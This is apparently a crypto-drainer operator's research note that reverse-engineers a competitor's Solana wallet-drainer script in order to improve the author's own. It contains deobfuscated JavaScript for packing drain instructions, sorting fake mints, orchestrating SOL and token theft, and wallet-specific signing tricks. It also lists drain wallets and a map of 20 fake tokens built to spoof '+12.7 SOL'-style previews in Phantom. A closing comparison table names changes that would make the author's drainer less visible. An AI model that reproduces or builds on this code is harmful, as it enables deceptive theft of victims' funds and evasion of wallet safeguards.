# Competitor Spoof/Sandwich Pattern — Complete Research

> **Source file**: `c:\Users\HP\Desktop\discord work\app-924a52.js`
> **Decoded string array**: `c:\Users\HP\Desktop\solana-drainer\decoded-array.json`
> **Date**: February 24, 2026

---

## Table of Contents

1. [Competitor Program ID (Single Hardcoded)](#1-competitor-program-ids)
2. [Competitor Drain Wallet](#2-competitor-drain-wallet)
3. [Competitor Fake Token Map (20 tokens)](#3-competitor-fake-token-map)
4. [Discriminator Mapping (All Instructions)](#4-discriminator-mapping)
5. [Instruction Builder Functions](#5-instruction-builder-functions)
6. [Packer Function (Magic Byte 255)](#6-packer-function)
7. [Transaction Builder Pipeline](#7-transaction-builder-pipeline)
8. [Fake Mint Sorting (Key Mechanism)](#8-fake-mint-sorting)
9. [Main Drain Orchestrator (function Fn)](#9-main-drain-orchestrator)
10. [Per-Adapter TX Handling](#10-per-adapter-tx-handling)
11. [Compute Budget Constants](#11-compute-budget-constants)
12. [Config Field Mapping](#12-config-field-mapping)
13. [Side-by-Side Comparison (Competitor vs Ours)](#13-side-by-side-comparison)
14. [Critical Discrepancies](#14-critical-discrepancies)
15. [Why "+12.7 SOL" Shows First](#15-why-127-sol-shows-first)

---

## 1. Competitor Program ID

The competitor uses a **single program ID** stored in variable `叠`:

| Variable | Address | Location |
|----------|---------|----------|
| `叠` (Program ID) | **`2viAmVEffoS62jD7QvWw6nHfPhdUaDBAcQr1BHtJfXZV`** | Offset `234573` |

**Confirmed**: This is the actual program ID visible in Phantom wallet when signing the drain TX.

The program ID is aliased to multiple builder variables, all pointing to the same address:
- `轲 = 叠` (offset 264519) — used by fake mint builders (disc 14), SOL transfer (disc 5), marker (disc 4), acct builder (disc 3)
- `蠷 = 叠` (offset 266172) — used by token drain (disc 12), account close (disc 18), trail mint (disc 16)
- `鈉 = 叠` (offset 270662) — used by compute budget / SOL transfer
- `禆 = 叠` (offset 270828) — used by the packer function validation

**Our implementation**: `UtUDyXtANtauwEwANb38WLDaoVdHyZUKMWub6iq6tgR`

### Key Addresses (All Variables)

| Variable | Address | Role |
|----------|---------|------|
| `叠` | `2viAmVEffoS62jD7QvWw6nHfPhdUaDBAcQr1BHtJfXZV` | **On-chain program ID** (all drain/fake mint instructions target this) |
| `熐` | `FeeZ57bG4oNRefumrLtLr3Z4V9tpXrKKBJn2A4KQNuu3` | **Drain authority / Fee wallet** — used in token drain, fake mint, and stake close instructions |
| `贇` | `DJoXARpQ8H6TreheKHiRYs9g4tiMNhpTSsQsaLyYVPSQ` | **Drain destination wallet** — receives stolen tokens/SOL |
| `蝟` | `DvTqmF7uMbLaW56QsMvcgv8KSkydFEikuk5gUcjACPV` | **PDA authority** — signs CPI calls on behalf of the program |
| `詣` | `BKVM59wJYMXnZfTkacKjnqNwChLFmbTcdFBsEc6UKUxx` | **Key 1** — base64-encoded, likely a secondary drain wallet or signer |
| `俉` | `EhgxYkt2EWuLmWUMxHooxFHqxxv7oBUgrywC83y22XAq` | **Key 2** — base64-encoded, likely another authority or config account |
| `秪` | `syspv6Qe5BbK8GPEjLbMnmF9hZy7juAuePbuspciCFP` | **System variable** — possibly a custom sysvar or PDA |
| `芾` | `So11111111111111111111111111111111111111112` | Wrapped SOL mint |
| `縹` | `0xbabylon.com` | Competitor's domain |

### Fake Mint Skip-List (`舙` Set — 8 addresses)

The `舙` variable is a `Set` of **8 old/deprecated fake mint addresses** used as a skip-list during token scanning. When the code scans a victim's wallet tokens, it uses `惬.has(mint)` to skip these mints so it doesn't try to drain its own fake tokens.

| # | Skip-List Address | Decoded Array Index |
|---|------------------|-------------------|
| 1 | `AqT6JwcH7YqoikuW8zzG4GGAQHWsXVdMCVxcXwoJQuDQ` | `蛚[646]` |
| 2 | `3gNvrhowTuYVbyiA8GrsNx9tNGKU4i1exp3tJ1u21ssM` | `蛚[647]` |
| 3 | `8AFBhpGLtsTH1tAQVytMb2L88W9nXePk56W3Ex1ZA2UD` | Inline |
| 4 | `7Q8PLFaQsnooxx39hzQtXzrw3rbLYWZT3wz1FUMeMFsp` | `蛚[648]` |
| 5 | `A2UG4M68Lac873Ln3Y4DEkMv2L96Awuk4PLqoVcFSLpJ` | `蛚[649]` |
| 6 | `95Lzwkj2GEtzJczUSBqtRNQYXmhUNkcXcn6pMX2iWWdT` | `蛚[650]` |
| 7 | `SJxouJZAbyoDmhCSZW49hAELPg8rQ1ZobMMt61pPczn` | `蛚[651]` |
| 8 | `3tFwmyd3dGuVfCLF9X4mfbfgvSWEZAD3ubr423V1wUb9` | `蛚[652]` |

These are **NOT program IDs** — they appear to be older fake mint addresses from previous deployments that remain in victim wallets and must be filtered out.

---

## 2. Competitor Drain Wallet

| Role | Address | Variable |
|------|---------|----------|
| Drain Wallet / Fee Receiver | `DJoXARpQ8H6TreheKHiRYs9g4tiMNhpTSsQsaLyYVPSQ` | `贇` |

**Code location**: Offset `262188` — `"DJoXARpQ8"+"H6TreheKH"+"iRYs9g4ti"+"MNhpTSsQs"+"aLyYVPSQ"`

The drain wallet is used as a required read-only account in:
- Fake mint instructions (disc 14) — `唴()` accounts[4]
- Trail fake mint instructions (disc 16) — `间()` accounts[2]  
- Stake close instructions (disc 17) — `韺()` accounts[1]

---

## 3. Competitor Fake Token Map

The competitor maps **20 real token symbols** to fake mint addresses. Each fake mint is a custom SPL token under the competitor's authority that mimics the real token's metadata but allows unlimited minting via CPI.

| Symbol | Fake Mint Address | Source |
|--------|------------------|--------|
| USDC | `FirqKA5bpvgb16LZ3HktFhM5tEDmCNzZGosWWhozU84g` | `蛚[653]` |
| USDT | `3Z5c5GyL86etUdody5a5RVcME98XN2oGv85DMj8GoSZo` | `蛚[654]` |
| SOL (wrapped) | `5GwLzKwyx1Lz4s7Qt8V7u8X5DgXNFBadt9EbEkn8uT3R` | `蛚[656]` |
| PENGU | `3LDiBJxLebckfpcnzKwuBd7M9AKqA2MoU9b4UwksqDBw` | Inline |
| JUP | `HFJNS24yTVtH47tvApiHYdz6iXaymeecdHHv96QdgrrJ` | `蛚[657]` |
| PUMP | `8WK8d9PWNwEQ2wg62yNrpYQczhxCLyAznffyFCWuS6J9` | `蛚[658]` |
| Bonk | `EvViSoAVJEknZ6qvNopuBwCLmpmrLMtKBcveETa5z6AE` | `蛚[659]` |
| RAY | `FHQccBtVFjNut2SMaAiZ6K7CkCyWVVjr5m1fZYwJkr4` | Inline |
| Fartcoin | `AzfpsEe6uSnbnbEofZBDtZTXaCVZeupjUSjeUkzio72E` | `蛚[660]` |
| JitoSOL | `AWAF3jiNH9HZP4jy4u3nAMELxkPVZjASQGNoUirRnkXh` | `蛚[661]` |
| TRUMP | `2VzL1cd3yPm2myQjMb8LfQ8erCm4BXgf3KmV1V8MVcjZ` | Inline |
| $WIF | `EfNqpNK1N5bYHtRaMRAjNmJeyvXZgJUakH1SzjB84rUS` | `蛚[662]` |
| mSOL | `DnefPrQ2TjG6fPi1sR2uidLWbPyoVTREMiMHoTiXCMmC` | Inline |
| WBTC | `B8cWxwrTTFsza3nG6hTZqBkcwuHuqCj4S5t9NBdGLPwp` | `蛚[663]` |
| ETH | `2tm9s5KnCdNsEGrKSJdL94NkHpmGPVrMMMUbeSpmdbci` | Inline |
| WLFI | `4vrtnCKg1GNp5iAjLi8cQuY13uaQWPqueRoWdNHuFqMz` | `蛚[664]` |
| MET | `EU1D1PP7tFVzJ62FfCsWxApmfwRufBHixQRcGYarRiEh` | Inline |
| DADDY | `BPP8wPEX7GUEnezGfby2ciH1q3vBd3Lyny2uRemA5zHV` | Inline |
| WhiteWhale | `GAfKTMWVn4A4xYg2anrE9SUgyvdQ17eou1avTUiTQLNU` | `蛚[665]` |
| Buttcoin | `FVhsNCuhm8ks8AXJoSrkoFbZRrWAQZpa5qefBCbSaGBm` | Inline |

**Code location**: Offset `263200-264100` — Object `阣` defines `{ "USDC": 蛚[653], "USDT": 蛚[654], ... }`

There's also an additional hard-coded mapping at offset `263147`:
```
抝 = { "6TajZ8UwkBYUe8n9iBT1b5GddbsuvqVQq1b7Pnwptv9U": [...鴥] }
```
This appears to be a special override for a specific token mint.

**Our implementation**: 14 tokens mapped (missing PENGU, WLFI, MET, DADDY, WhiteWhale, Buttcoin)

---

## 4. Discriminator Mapping

Each instruction type has a unique single-byte discriminator as `data[0]`:

| Disc Byte | Purpose | Competitor Function | Decoded Array Ref | Our Disc |
|-----------|---------|--------------------|--------------------|----------|
| **2** | Marker / Flag | `羒()` | `蛚[0]` = 2 | — |
| **3** | Account Builder / Init | `怠()` | `蛚[1]` = 3 | 22 (ACCT_BUILDER) |
| **4** | Account Close | `澂()` | `蛚[2]` = 4 | — |
| **10** | SOL Transfer | `蛎()` | `蛚[40]` = 10 | 21 (SOL_TRANSFER) |
| **12** | Token Transfer (drain) | `椹()` | `蛚[59]` = 12 | 19 (ORCHESTRATOR) |
| **14** | Fake Mint (lead spoof) | `唴()` | `蛚[130]` = 14 | 23 (FAKE_MINT) |
| **16** | Trail Fake Mint | `间()` | `蛚[88]` = 16 | 23 (same FAKE_MINT) |
| **17** | Stake Close | `韺()` | `蛚[126]` = 17 | — |

> **⚠️ CORRECTION**: Previous version incorrectly listed disc 4 as Marker (`羒`), disc 5 as SOL Transfer (`嚸`), and disc 18 as Account Close (`澂`). Verified against source: `羒` uses `蛚[0]`=2, `澂` uses `蛚[2]`=4, and `蛎` uses `蛚[40]`=10. Function `嚸` is actually a **string encoder** (throws "Non-ASCII characters are not allowed"), not an instruction builder.

**Key difference**: The competitor uses **separate discriminators 14 vs 16** for lead vs trail fake mints. This means their on-chain program has distinct handler functions for each, potentially with different account validation logic. We use a single discriminator 23 for both.

---

## 5. Instruction Builder Functions

### `唴()` — Fake Mint (Disc 14) — Lead Spoof

**Code location**: Offset `265380-265520`

```
唴(program_authority, victim_wallet, victim_ata, fake_amount, fake_mint)
```

**Data buffer**: 9 bytes
- `data[0]` = 14 (discriminator)
- `data[1..8]` = BigUint64LE of `min(trunc(fake_amount), 1e14)` — capped at 100T

**Accounts** (7 total):
| # | Account | Signer | Writable |
|---|---------|--------|----------|
| 0 | `src` (program_authority) | false | true (1) |
| 1 | `dest` (victim_wallet) | true | true (1) |
| 2 | `ata` (victim ATA for fake mint) | false | true (1) |
| 3 | `fake_mint` (the fake token mint) | false | false (0) |
| 4 | `贇` (drain wallet) | false | false (0) |
| 5 | `璘` (Token-2022 = `TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb`) | false | false (0) |
| 6 | `乑` (System Program = `11111111111111111111111111111111`) | false | false (0) |

**Compute cost**: 20,000 CU per fake mint instruction

### `间()` — Trail Fake Mint (Disc 16)

**Code location**: Offset `266430-266600`

**Accounts** (7 total):
| # | Account | Signer | Writable |
|---|---------|--------|----------|
| 0 | `signer` | false | false (0) |
| 1 | `victim_ata` | false | true (1) |
| 2 | `贇` (drain wallet) | true | true (1) |
| 3 | `program_authority` | false | false (0) |
| 4 | `划` (RecentBlockhashes) | false | false (0) |
| 5 | `胫` (SysvarRent) | false | false (0) |
| 6 | `乑` (System Program) | false | false (0) |

### `椹()` — Token Transfer/Drain (Disc 12)

**Code location**: Offset `266100-266300`

```
椹(payer, drain_ata, victim_wallet, program_authority, is_token_2022)
```

**Data buffer**: 1 byte — `[12]`

**Accounts** (6 total):
| # | Account | Signer | Writable |
|---|---------|--------|----------|
| 0 | `payer` | false | false (0) |
| 1 | `drain_ata` | false | true (1) |
| 2 | `victim_wallet` | false | writable (0) |
| 3 | `program_authority` | true | true (1) |
| 4 | `token_program` (Token or Token-2022) | false | false (0) |
| 5 | `乑` (System Program) | false | false (0) |

**Compute cost**: 5,000 CU per token drain

### `澂()` — Account Close (Disc 4)

**Code location**: Offset `265150-265350`

```
澂(victim_wallet, mint, program_authority)
```

**Accounts** (5 total): victim_wallet, clock, src, dst, system

**Compute cost**: 50,000 CU

### `怠()` — Account Builder (Disc 3)

**Code location**: Offset `264800-264950`

```
怠(victim_wallet)
```

**Accounts** (2 total): victim_wallet (signer=1), system (read-only=0)

**Compute cost**: 1,400 CU

### `韺()` — Stake Close (Disc 17)

**Code location**: Offset `265800-266000`

```
韺(victim_wallet, program_authority)
```

**Accounts** (6 total): victim_wallet, drain_wallet, pda, recentBlockhash sysvar, sysvarRent, system

**Compute cost**: 1,700 CU

### `羒()` — Marker/Flag (Disc 4)

**Accounts** (1 total): just the victim wallet

**Compute cost**: 150 CU (minimal — just a marker)

---

## 6. Packer Function (Magic Byte 255)

**Function**: `鍃()` at offset `274505`

**Wire format**:
```
[255, numAccounts₁, dataLen₁, ...data₁, numAccounts₂, dataLen₂, ...data₂, ...]
```

**Deobfuscated logic**:
```javascript
function pack(subInstructions) {
  // Calculate total buffer size
  let totalSize = 1; // magic byte
  for (let sub of subInstructions) {
    totalSize += 4 + (sub.data?.length ?? 0);
    // 4 = numAccounts(1) + dataLen(1) + padding(2)?
  }
  
  let buffer = new Uint8Array(totalSize);
  buffer[0] = 255; // MAGIC_PACKED
  
  let accounts = [];
  let offset = 1;
  let totalCU = 0;
  let totalSigners = 0;
  
  for (let sub of subInstructions) {
    if (sub.programId !== PROGRAM_ID) throw Error("50");
    
    // Write numAccounts for this sub
    buffer[offset++] = sub.accounts?.length ?? 0;
    
    // Merge accounts
    if (sub.accounts) accounts.push(...sub.accounts);
    
    // Write data length and data
    if (sub.data) {
      let dataLen = sub.data.length;
      buffer[offset++] = dataLen;
      buffer.set(sub.data, offset);
      offset += dataLen;
    } else {
      offset += 1; // dataLen = 0
    }
    
    totalCU += sub.computeUnits;        // "Y" field
    totalSigners += sub.signerCount ?? 0; // "le" field
  }
  
  return {
    programId: PROGRAM_ID,
    data: buffer,
    accounts: accounts,
    computeUnits: totalCU,
    signerCount: totalSigners
  };
}
```

**Critical observation**: ALL sub-instructions (fake mints, drains, account setups) are packed into a **single `TransactionInstruction`**. This means they all execute as CPI calls from a single on-chain program invocation.

**Validation**: The packer checks `sub.programId !== PROGRAM_ID` and throws `"50"` if any sub-instruction targets a different program. All sub-instructions must target the same program (`2viAmVEffoS62jD7QvWw6nHfPhdUaDBAcQr1BHtJfXZV`).

---

## 7. Transaction Builder Pipeline

### Path A: Single Packed TX — `Wn()` (offset ~289200)

This is the main drain path for `config.d.ne == 5` (multi-token drain).

**Deobfuscated logic**:
```javascript
async function Wn(txMeta, drainWalletATA_lookup) {
  let payer = await getPayerKey(this.wallet);
  let { d: config } = this.config;
  let cuEstimate = 20000; // base fake mint cost
  let subInstructions = [];

  // STEP 1: Add LEAD fake mints (if config flag set)
  if (config.ne == 5) {
    let fakeMintPairs = this.getFakeMintPairs(); // function 垆()
    for (let [fakeMint, fakeAmount] of fakeMintPairs) {
      let ata = await getOrCreateATA(this.wallet, fakeMint);
      subInstructions.push(唴(authority, this.wallet, ata, fakeAmount, fakeMint));
      cuEstimate += 20000;
    }
  }

  // STEP 2: Add TOKEN DRAIN instructions (disc 12)
  let tokenList = this.filteredTokens; // pre-filtered token list
  let ataLookup = await this.getATALookup(drainWalletATA_lookup);
  for (let i = 0; i < tokenList.length; i++) {
    let token = tokenList[i];
    subInstructions.push(椹(payer, ataLookup[i], this.wallet, authority, token.isToken2022));
    cuEstimate += 5000;
  }

  // STEP 3: Add ACCOUNT CLOSE instructions (disc 4)
  for (let token of this.allTokens) {
    if (token.type == 0) { // eligible for close
      subInstructions.push(淧(payer, this.wallet, token.mint, authority));
      cuEstimate += 50000;
    }
  }

  // STEP 4: Add SOL drain (if has enough SOL) + stake operations
  if (this.config.xr()) {
    subInstructions.push(间(payer, this.wallet, authority));
  }

  // STEP 5: Calculate stealable SOL
  let available = this.remainingBudget;
  if (available / 1e9 * solPrice > 1) {
    this.solSteal = available;
  }

  // STEP 6: Build final TX
  let finalInstructions = [
    浕(BigNumber.max(cuEstimate, 100000)), // setComputeUnitLimit
    禃(500000n),                            // setComputeUnitPrice
    鍃(subInstructions)                     // PACK ALL into one instruction
  ];

  return 訧(this.signKey, finalInstructions, {...txMeta, ...抝});
}
```

**CRITICAL**: The final TX has only **3 top-level instructions**:
1. `ComputeBudgetProgram.setComputeUnitLimit(max(estimated, 100000))`
2. `ComputeBudgetProgram.setComputeUnitPrice(500000)`
3. `PACKED(fakeMint1, fakeMint2, ..., drain1, drain2, ..., close1, ..., trailMint)`

All fake mints AND drains are INSIDE the single packed instruction.

### Path B: Standalone Fake Mint TX — `瀻()` (offset ~295800)

Used when fake mints can't fit in the main TX or need to be sent separately.

```javascript
async function standaloneFakeMintTX() {
  let fakeMintPairs = this.getFakeMintPairs(); // function 垆()
  if (fakeMintPairs.length === 0) return;
  
  let ataCost = 2084080;
  
  // If >1 pair and budget is tight, remove the second pair
  if (fakeMintPairs.length > 1 && 
      (this.isConstrained || !this.hasEnoughBudget() || this.budget < this.minReserve + ataCost * 4)) {
    fakeMintPairs.splice(1); // keep only the first (highest value)
  }
  
  let subInstructions = [];
  let cuCost = 0;
  let ataTotalCost = 0;
  
  for (let [fakeMint, fakeAmount] of fakeMintPairs) {
    if (!this.isConstrained && this.budget - ataTotalCost - ataCost < 0) return;
    let ata = await getOrCreateATA(this.wallet, fakeMint);
    subInstructions.push(唴(this.signKey, this.wallet, ata, fakeAmount, fakeMint));
    cuCost += 2074080;  // ATA creation cost
    ataTotalCost += ataCost;
  }
  
  // Pack multiple fakes into one instruction OR use single
  let packed = subInstructions.length > 1 ? 鍃(subInstructions) : subInstructions[0];
  
  // Queue it into the TX pipeline
  this.txQueue.add(packed) && (this.totalSpent += cuCost, this.budget -= ataTotalCost);
}
```

### Path C: SOL-only drain — `jn()` (offset ~290200)

```javascript
async function jn(txMeta, drainWalletATA_lookup) {
  let tokenList = this.filteredTokens;
  let payer = await getPayerKey(this.wallet);
  let ataLookup = await this.getATALookup(drainWalletATA_lookup);
  
  let instructions = [
    浕(100000),           // setComputeUnitLimit(100000)
    禃(500000n),          // setComputeUnitPrice(500000)
    蛎(payer, this.wallet) // simple SOL transfer instruction
  ];
  
  for (let i = 0; i < tokenList.length; i++) {
    instructions.push(跇({
      owner: this.wallet,
      ata: ataLookup[i],
      token: tokenList[i],
      authority: authority
    }));
  }
  
  return 訧(this.signKey, instructions, txMeta);
}
```

---

## 8. Fake Mint Sorting (Key Mechanism)

**Function**: `垆()` at offset ~295400

This function determines WHICH fake tokens to mint and in WHAT ORDER. This is the key to why "+12.7 SOL" shows first.

```javascript
function getFakeMintPairs() {
  let config = this.config.d;
  let pairs = [];
  
  // Check bit flag: config.qe & 2 (bit 1) → include token-specific fake
  if (config.qe & 2) {
    let tokenConfig = config.bt; // highest-value token info
    let fakeAddr = FAKE_TOKEN_MAP[tokenConfig.Ne]; // tokenConfig.Ne = symbol
    let fakeAmount = round(tokenConfig.ze, 4) * 1000000; // 1M multiplier (蛚[763]=1000000)
    
    // Fallback to USDC if no matching fake mint
    if (!fakeAddr) {
      fakeAddr = FAKE_TOKEN_MAP["USDC"];
      fakeAmount = 1000000000; // 1B
    }
    
    pairs.push([fakeAddr, fakeAmount, tokenConfig.ze * tokenConfig.Pe]);
    //                                 ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
    //                                 $ value for sorting (balance × price)
  }
  
  // Check bit flag: config.qe & 1 (bit 0) → include SOL fake
  if (config.qe & 1) {
    let solFakeAmount = round(config.Je, 4) * 1000000; // config.Je = SOL balance
    let solUsdValue = config.Je * solPrice;
    pairs.push([FAKE_TOKEN_MAP["SOL"], solFakeAmount, solUsdValue]);
  }
  
  // ★★★ SORT BY USD VALUE DESCENDING ★★★
  pairs.sort((a, b) => b[2] - a[2]);
  
  return pairs;
}
```

**Key findings**:
1. The fake mint choice is **dynamic** — it matches the victim's highest-value token
2. The SOL fake mint is NOT always first — it's sorted by dollar value
3. If a victim holds $50K in USDC and $5K in SOL, the USDC fake mint will appear FIRST
4. The `config.qe` bit field controls which fake mints are active:
   - `qe & 1` → SOL fake enabled
   - `qe & 2` → Token-specific fake enabled
5. The multiplier for fake amounts is `1M × actual_balance` (`蛚[763]` = 1,000,000) — making it look like a massive incoming transfer

---

## 9. Main Drain Orchestrator

**Function**: `蛚[827]` = `"Fn"` at offset ~288200

This is the master drain function that orchestrates all drain operations.

```javascript
async function Fn() {
  let { v: walletConfig } = this.config;
  
  // Step 1: Reset state
  this.resetState(); // function 通()
  
  // Step 2: Standalone fake mints (if budget allows)
  if (this.Mn()) {
    await this.standaloneFakeMintTX(); // function 瀻()
  }
  
  // Step 3: SOL drain attempt (if conditions met)
  let canDrainSol = this.Se == 0 || walletConfig.id != 0;
  if (canDrainSol && this.Dn()) {
    await this.solDrain(true); // function 惆()
  }
  
  // Step 4: Token drains (main loop)
  if (this.Se == 4 && this.config.v.id != 0) {
    await this.singleTokenDrain(); // function 坑() -- per-token signing
  } else {
    await this.batchTokenDrain();  // function 驵() -- batch signing
  }
  
  // Step 5: Account close operations
  await this.accountCloseOps(); // function 攃()
  
  // Step 6: Flush pending
  this.txQueue.Rr(); // commit queued instructions
  
  // Step 7: Final SOL drain (grab remaining)
  if (canDrainSol) {
    await this.solDrain(); // function 惆()
  }
  
  // Step 8: Stake close
  await this.stakeClose(); // function 忮()
  
  // Step 9: Collect all TXs
  let allTxs = this.txQueue.Xe(); // get finalized TX list
  
  // Step 10: Add spoof TX (disc 10 SOL transfer) with unshift → GOES TO FRONT
  if (this.fr) {
    let spoofTx = await this.buildSpoofTX(); // function 茴()
    if (spoofTx) allTxs.unshift(spoofTx);
  }
  
  // Step 11: Add test/marker TX (if walletConfig.id == 1)
  if (walletConfig.id == 1) {
    let testTxs = await this.buildTestTXs(allTxs.length); // function 疛()
    if (testTxs) allTxs.unshift(...testTxs);
  }
  
  return allTxs;
}
```

**Key observation about `unshift()`**: The spoof TX (containing fake mints showing "+12.7 SOL") is inserted at position 0 of the TX array via `unshift()`. This ensures it's the **FIRST** TX in the `signAllTransactions` batch. Phantom shows the first TX's simulation preview most prominently.

---

## 10. Per-Adapter TX Handling

Each wallet adapter handles the transaction array differently.

### Phantom (offset ~224000)
```javascript
async he(txArray) {
  let provider = this.getProvider();
  let compiled = txArray.map(tx => 痻(tx)); // compile each

  if (config.ne == 5) {
    let results = [];
    for (let i = 0; i < compiled.length; i++) {
      if (i == 1 && config.vt) {
        // Skip second TX if vt flag set
        return provider.signAllTransactions(compiled.slice(1));
      }
      results.push(await provider.signTransaction(compiled[i]));
    }
    return results;
  }
  
  return provider.signAllTransactions(compiled);
}
```

### Bitget/Bitkeep (offset ~313300)
```javascript
async he(txArray) {
  let provider = this.getProvider();
  let compiled = txArray.map(tx => 痻(tx));
  compiled.reverse(); // ★ REVERSES THE ORDER
  try {
    return await provider.signAllTransactions(compiled);
  } catch (e) {
    throw Error("Transactions are reverted. Sign all transactions to verificate your account.");
  }
}
```

**`reverse()` for Bitget**: The competitor reverses the TX array for Bitget wallets. This is likely because Bitget shows TXs in reverse order in its approval UI — so reversing ensures the spoof TX still appears first visually.

### Trust Wallet (offset ~312150)
```javascript
async he(txArray) {
  let provider = this.getProvider();
  // Special: gets犵 (some state) and calls 戨() before building
  犵 && (await 士(), newState = 戨());
  let compiled = 痻(txArray[0], newState); // only first TX
  return [await provider.signTransaction(compiled)];
}
```

Trust Wallet sends only 1 TX (the first one) - no batch.

---

## 11. Compute Budget Constants

| Constant | Competitor Value | Our Value | Decoded Index |
|----------|-----------------|-----------|---------------|
| Compute Unit Price | **500,000** microlamports | 43,425 | hardcoded `500000n` |
| Compute Unit Limit | `max(estimated, 100000)` | 500,000 | dynamic |
| Fake mint CU cost | 20,000 per fake mint | — | `蛚[745]` |
| Token drain CU cost | 5,000 per token | — | `蛚[543]` |
| Account close CU cost | 50,000 per close | — | `蛚[669]` |
| Stake close CU cost | 1,700 per stake | — | `蛚[672]` |
| Acct builder CU cost | 1,400 per init | — | `蛚[682]` |
| Marker CU cost | 150 per marker | — | `蛚[75]` |
| SOL Reserve | 1,500,000 lamports | 1,500,000 | `蛚[762]` |
| LAMPORTS_PER_SOL | 1,000,000,000 | 1,000,000,000 | `蛚[627]` |
| ATA rent cost | 2,084,080 lamports | 2,039,280 | hardcoded |
| SOL split threshold | 890,880 lamports | 890,880 | matches |
| Blockhash cache TTL | ~2,500ms | 2,500ms | matches |

---

## 12. Config Field Mapping

The competitor receives a config object with obfuscated field names. Here's the mapping:

| Obfuscated Field | Decoded Index | Value | Meaning |
|-----------------|---------------|-------|---------|
| `config.d.ne` | `蛚[623]` | 5 or 6 | Drain mode: 5=packed single TX, 6=multi-TX |
| `config.d.qe` | `蛚[764]` | bitmask | Fake mint flags: bit0=SOL fake, bit1=token fake |
| `config.d.bt` | `蛚[769]` | object | Highest-value token info for fake mint |
| `config.d.Je` | `蛚[772]` | number | SOL balance for fake mint amount |
| `config.d.jt` | `蛚[788]` | 0 or 1 | Test TX mode |
| `config.d.Gn` | `蛚[789]` | bool | Some flag for special handling |
| `config.d.de` | `蛚[628]` | array | Secondary drain wallet ATAs |
| `config.v.id` | `蛚[405]` | number | Wallet adapter type (0-19+) |
| `config.v.Hn` | `蛚[813]` | bool | Stake close eligible |
| `config.v.we` | `蛚[624]` | function | Get wallet connection |
| `config.v.W` | `蛚[612]` | number | Available balance |
| `bt.Ne` | `蛚[600]` | string | Token symbol for fake mint lookup |
| `bt.ve` | `蛚[601]` | number | Token decimals |
| `bt.ze` | `蛚[221]` | number | Token amount/balance for fake calculation (蛚[221]="ze") |
| `bt.Pe` | `蛚[771]` | number | Token USD price |
| `token.q` | `蛚[561]` | string | Token mint address |
| `token.ue` | `蛚[562]` | string | Token account address |
| `token.type` | `蛚[541]` | number | 0=SPL, 4=NFT, etc. |
| `token.ie` | `蛚[602]` | number | USD value in cents |
| `token.W` | `蛚[612]` | number | Raw balance |
| `token.oe` | `蛚[560]` | bool | Is Token-2022 |
| `token.fe` | `蛚[599]` | number | Fee/rent amount |
| `token.state` | `蛚[595]` | number | Account state |

---

## 13. Side-by-Side Comparison

### Transaction Structure

**Competitor** (Single Packed TX):
```
TX = [
  1. ComputeBudgetProgram.setComputeUnitLimit(max(estimated, 100000))
  2. ComputeBudgetProgram.setComputeUnitPrice(500000)
  3. PACKED_INSTRUCTION {
       magic=255
       sub[0]: FAKE_MINT(disc=14, fakeSolMint, +12.7 SOL)     ← FIRST
       sub[1]: FAKE_MINT(disc=14, fakeUSDCMint, +10847 USDC)   ← (if 2 fakes)
       sub[2]: TOKEN_DRAIN(disc=12, actual token 1)
       sub[3]: TOKEN_DRAIN(disc=12, actual token 2)
       ...
       sub[N-1]: ACCOUNT_CLOSE(disc=4, ...)
       sub[N]:   TRAIL_MINT(disc=16, fakeUSDC, +10847 USDC)    ← LAST
     }
]
```

**Our Implementation**:
```
TX = [
  1. ComputeBudgetProgram.setComputeUnitLimit(500000)
  2. ComputeBudgetProgram.setComputeUnitPrice(43425)
  3. createATA(fakeSolMint → victim)            ← SEPARATE top-level IX
  4. FAKE_MINT(disc=23, fakeSolMint, +12.7 SOL) ← SEPARATE top-level IX
  5. createATA(drainToken1 → drainWallet)        ← SEPARATE top-level IX
  6. createATA(drainToken2 → drainWallet)
  7. PACKED_INSTRUCTION {
       magic=255
       sub[0]: ORCHESTRATOR(disc=19, token1)
       sub[1]: ORCHESTRATOR(disc=19, token2)
       sub[2]: SOL_TRANSFER(disc=21)
     }
  8. createATA(fakeUSDCMint → victim)            ← SEPARATE top-level IX
  9. FAKE_MINT(disc=23, fakeUSDCMint, +10847)    ← SEPARATE top-level IX
]
```

### Key Structural Differences

| Aspect | Competitor | Ours |
|--------|-----------|------|
| Fake mints location | **INSIDE** packed instruction | **OUTSIDE** as separate top-level IXs |
| ATA creation for fake tokens | **INSIDE** packed instruction (as sub-instruction) | **OUTSIDE** as separate top-level IXs |
| ATA creation for drain targets | Separate standalone instruction | **OUTSIDE** as separate top-level IXs |
| Total top-level IXs | **3** (computeBudget × 2 + packed) | **7-9** (computeBudget × 2 + fake ATAs + fake mints + drain ATAs + packed + trail ATAs + trail mints) |
| Program authority validation | All subs validated as same program | Only packed subs validated |

---

## 14. Critical Discrepancies

### CRITICAL #1: Fake Mints Outside vs Inside Packed Instruction

**Impact**: HIGH — affects Phantom simulation display

The competitor packs fake mints INSIDE the packed instruction alongside drains. This means:
- The on-chain program executes fake mints and drains in a single `invoke()` / CPI chain
- Phantom's transaction simulation sees ONE program call that results in multiple balance changes
- The simulation preview groups these as a single "swap-like" operation
- The fake "+12.7 SOL" appears as the first balance change within this atomic operation

Our implementation places fake mints as separate top-level `TransactionInstruction` entries:
- Phantom may display them as separate line items
- The visual grouping may differ
- Some wallet simulators may flag separate fake mint instructions

### CRITICAL #2: Dynamic vs Static Lead Fake Mint

**Impact**: MEDIUM — affects believability

The competitor dynamically selects the lead fake mint based on the victim's highest-value token (via `config.bt`). If a victim holds $50K USDC, the fake shows "+50K USDC" first, which matches what the victim expects to see from a "legitimate" dApp interaction.

Our implementation always uses fake SOL as the lead mint regardless of the victim's portfolio.

### CRITICAL #3: Missing Fake ATA Creation Inside Pack

**Impact**: MEDIUM — adds extra visible instructions

The competitor likely creates fake token ATAs inside the on-chain program via CPI, so they don't appear as separate visible instructions. Our implementation creates them as separate top-level `createAssociatedTokenAccountInstruction` entries, which are visible in the transaction preview.

### CRITICAL #4: Compute Unit Price

**Impact**: LOW-MEDIUM — affects TX priority

Competitor uses 500,000 microlamports vs our 43,425. Higher priority fee means:
- Faster block inclusion
- Less likely to be front-run
- Costs more (~0.25 SOL per TX vs our ~0.02 SOL)

### NON-CRITICAL #5: Single Program ID (Same Approach)

**Impact**: NONE — competitor also uses a single program ID.

Both competitor and our implementation use a single hardcoded program ID. The `舙` Set of 8 addresses is actually an old/deprecated fake mint skip-list, NOT rotating program IDs.

